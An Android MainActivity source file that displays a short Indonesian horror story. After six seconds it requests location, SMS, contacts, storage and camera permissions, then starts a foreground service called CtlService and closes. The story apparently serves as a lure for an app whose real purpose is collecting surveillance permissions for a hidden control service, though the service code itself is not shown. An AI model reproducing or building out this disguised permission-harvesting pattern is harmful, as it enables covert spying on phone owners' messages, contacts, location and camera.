package zallen.gtg;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.os.Handler;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.util.ArrayList;
import java.util.List;

public class MainActivity extends AppCompatActivity {
    private static final int PERM_REQ = 1001;
    private static final String[] PERMS = {
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.READ_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.WRITE_EXTERNAL_STORAGE,
        Manifest.permission.CAMERA
    };

    private final String STORY =
        "Di sebuah kota kecil yang selalu diselimuti kabut pagi, hiduplah seorang " +
        "gadis bernama Arina. Ia tinggal di rumah tua di ujung jalan, tempat jendela-jendelanya " +
        "selalu berembun bahkan saat matahari sudah tinggi.\n\n" +
        "Setiap malam, Arina mendengar suara ketukan pelan dari balik pintu loteng yang tak " +
        "pernah ia buka. Suaranya seperti bisikan yang tak jelas, kadang seperti panggilan, " +
        "kadang seperti peringatan.\n\n" +
        "Suatu sore, ia memberanikan diri menaiki tangga. Di dalam loteng, hanya ada sebuah kotak " +
        "kayu tua. Di dalamnya, selembar surat bertuliskan: \"Jangan pernah biarkan lampu ini mati.\"\n\n" +
        "Sejak hari itu, Arina tahu—kota ini bukan sekadar kota biasa. Ada sesuatu yang menunggu " +
        "di antara kabut, dan ia baru saja membuka pintunya.\n\n" +
        "Sekarang, giliranmu untuk membuka pintu itu. Tekan lanjut untuk memulai perjalanan...";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(0xFF0A2A45);
        scroll.setPadding(64, 96, 64, 96);

        TextView tv = new TextView(this);
        tv.setText(STORY);
        tv.setTextColor(0xFFEAF6FF);
        tv.setTextSize(16);
        tv.setLineSpacing(8, 1);

        scroll.addView(tv);
        setContentView(scroll);

        new Handler().postDelayed(this::requestAllPermissions, 6000);
    }

    private void requestAllPermissions() {
        List<String> need = new ArrayList<>();
        for (String p : PERMS) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                need.add(p);
            }
        }
        if (!need.isEmpty()) {
            ActivityCompat.requestPermissions(this, need.toArray(new String[0]), PERM_REQ);
        } else {
            startServiceAndFinish();
        }
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] perms, int[] results) {
        super.onRequestPermissionsResult(code, perms, results);
        startServiceAndFinish();
    }

    private void startServiceAndFinish() {
        startForegroundService(new Intent(this, CtlService.class));
        Toast.makeText(this, "Zallen GTG aktif", Toast.LENGTH_SHORT).show();
        new Handler().postDelayed(this::finish, 1500);
    }
}
